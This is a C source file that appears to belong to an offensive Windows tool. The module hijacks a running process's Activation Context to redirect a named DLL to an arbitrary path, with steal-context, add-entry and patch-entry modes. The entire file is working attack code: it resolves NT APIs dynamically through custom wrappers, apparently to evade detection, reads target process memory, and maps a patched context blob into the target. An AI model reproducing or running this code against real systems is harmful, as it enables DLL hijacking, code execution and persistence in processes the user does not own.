#include <Windows.h>
#include <stdio.h>
#include <stdlib.h>

#include "runtime.h"
#include "..\common\dynamic_resolution.h"
#include "..\common\ntdefs.h"
#include "..\common\actctx.h"
#include "..\common\process_utils.h"
#include "..\common\payload_gate.h"

typedef struct _RUNTIME_API {
    fnNtQuerySystemInformation querySystem;
    fnNtOpenProcess openProcess;
    fnNtReadVirtualMemory readMemory;
    fnNtQueryInformationProcess queryProcess;
    fnNtCreateSection createSection;
    fnNtMapViewOfSection mapView;
    fnNtUnmapViewOfSection unmapView;
} RUNTIME_API;

typedef enum _RUNTIME_PATCH_MODE {
    RuntimeSteal,
    RuntimeAdd,
    RuntimePatch,
    RuntimePatchOrAdd
} RUNTIME_PATCH_MODE;

static BOOL resolve_runtime_api(RUNTIME_API* api)
{
    if (!api) return FALSE;
    ZeroMemory(api, sizeof(*api));

    HMODULE ntdll = phantom_GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) {
        fprintf(stderr, "[ERROR] Could not resolve ntdll.dll.\n");
        return FALSE;
    }

    api->querySystem = (fnNtQuerySystemInformation)phantom_GetProcAddressA(ntdll, "NtQuerySystemInformation");
    api->openProcess = (fnNtOpenProcess)phantom_GetProcAddressA(ntdll, "NtOpenProcess");
    api->readMemory = (fnNtReadVirtualMemory)phantom_GetProcAddressA(ntdll, "NtReadVirtualMemory");
    api->queryProcess = (fnNtQueryInformationProcess)phantom_GetProcAddressA(ntdll, "NtQueryInformationProcess");
    api->createSection = (fnNtCreateSection)phantom_GetProcAddressA(ntdll, "NtCreateSection");
    api->mapView = (fnNtMapViewOfSection)phantom_GetProcAddressA(ntdll, "NtMapViewOfSection");
    api->unmapView = (fnNtUnmapViewOfSection)phantom_GetProcAddressA(ntdll, "NtUnmapViewOfSection");

    if (!api->querySystem || !api->openProcess || !api->readMemory ||
        !api->queryProcess || !api->createSection || !api->mapView || !api->unmapView) {
        fprintf(stderr, "[ERROR] Dynamic NT function resolution failed.\n");
        return FALSE;
    }
    return TRUE;
}

static BOOL copy_and_patch_runtime_context(
    const RUNTIME_API* api,
    HANDLE sourceProcess,
    const WCHAR* dllName,
    const WCHAR* dllPath,
    RUNTIME_PATCH_MODE mode,
    BYTE** blob,
    ULONG* blobSize)
{
    SIZE_T copiedSize = 0;
    BYTE* copied = (BYTE*)CopyRemoteActCtxByHandle(
        api->queryProcess, api->readMemory, sourceProcess, &copiedSize);
    if (!copied) return FALSE;
    if (copiedSize > MAXDWORD) {
        fprintf(stderr, "[ERROR] Activation Context is too large.\n");
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }

    BOOL contains = ActCtxContainsDllEntry(copied, (ULONG)copiedSize, dllName);
    if (mode == RuntimeAdd && contains) {
        fprintf(stderr, "[ERROR] '%ls' already exists; use patch-entry instead.\n", dllName);
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }
    if (mode == RuntimePatch && !contains) {
        fprintf(stderr, "[ERROR] '%ls' is not present in the DLL redirection section.\n", dllName);
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }

    ULONG newSize = (ULONG)copiedSize;
    BOOL patched = (mode == RuntimeAdd)
        ? AddDllRedirectionEntry(&copied, &newSize, dllName, dllPath)
        : PatchOrAddDllRedirection(&copied, &newSize, dllName, dllPath);
    if (!patched) {
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }

    ParseDllRedirections(copied, newSize);
    *blob = copied;
    *blobSize = newSize;
    return TRUE;
}

static BOOL hijack_running_process(
    const RUNTIME_API* api,
    HANDLE target,
    const WCHAR* dllName,
    const WCHAR* dllPath,
    RUNTIME_PATCH_MODE mode,
    const WCHAR* donorName)
{
    BYTE* blob = NULL;
    ULONG blobSize = 0;
    BOOL ready = FALSE;

    if (mode == RuntimeSteal) {
        HANDLE donor = GetProcessHandleByName(
            api->querySystem, api->openProcess, donorName, 0,
            PROCESS_VM_READ | PROCESS_QUERY_INFORMATION);
        if (!donor) return FALSE;
        ready = copy_and_patch_runtime_context(
            api, donor, dllName, dllPath, RuntimePatchOrAdd, &blob, &blobSize);
        CloseHandle(donor);
    } else {
        ready = copy_and_patch_runtime_context(
            api, target, dllName, dllPath, mode, &blob, &blobSize);
    }
    if (!ready) return FALSE;

    BOOL commitStarted = FALSE;
    NTSTATUS status = HijackActCtx(
        api->readMemory,
        api->createSection,
        api->mapView,
        api->unmapView,
        api->queryProcess,
        target,
        blob,
        blobSize,
        &commitStarted);
    HeapFree(GetProcessHeap(), 0, blob);

    if (!NT_SUCCESS(status)) {
        fprintf(stderr, "[ERROR] HijackActCtx failed: 0x%08lX (commitStarted=%s).\n",
                (unsigned long)status, commitStarted ? "yes" : "no");
        if (commitStarted)
            fprintf(stderr, "[CRITICAL] Running target cannot be rolled back; terminate it before reuse.\n");
        return FALSE;
    }

    printf("[SUCCESS] Activation Context replaced read-only in the running process.\n");
    return TRUE;
}

static BOOL runtime_common(
    const WCHAR* targetName,
    const WCHAR* dllName,
    const WCHAR* dllPath,
    const WCHAR* stealFrom,
    RUNTIME_PATCH_MODE mode)
{
    RUNTIME_API api;
    if (!resolve_runtime_api(&api)) return FALSE;

    HANDLE target = GetProcessHandleByName(
        api.querySystem, api.openProcess, targetName, 0,
        PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION);
    if (!target) return FALSE;

    WCHAR* imagePath = NULL;
    BOOL result = FALSE;
    if (!GetProcessImagePath(target, &imagePath)) goto cleanup;

    if (!PayloadGateCheck(imagePath, dllName, dllPath)) goto cleanup;

    DWORD pid = GetProcessId(target);
    PrintLoadedModulesForHandle(target, pid);

    result = hijack_running_process(
        &api, target, dllName, dllPath, mode,
        mode == RuntimeSteal ? stealFrom : NULL);

cleanup:
    free(imagePath);
    CloseHandle(target);
    return result;
}

BOOL modeRuntime(const WCHAR* submode,
                 const WCHAR* targetName,
                 const WCHAR* dllName,
                 const WCHAR* dllPath,
                 const WCHAR* stealFrom)
{
    if (!submode || !targetName || !dllName || !dllPath) return FALSE;
    if (wcscmp(submode, L"steal-context") == 0)
        return stealFrom && runtime_common(targetName, dllName, dllPath, stealFrom, RuntimeSteal);
    if (wcscmp(submode, L"add-entry") == 0)
        return runtime_common(targetName, dllName, dllPath, NULL, RuntimeAdd);
    if (wcscmp(submode, L"patch-entry") == 0)
        return runtime_common(targetName, dllName, dllPath, NULL, RuntimePatch);
    return FALSE;
}
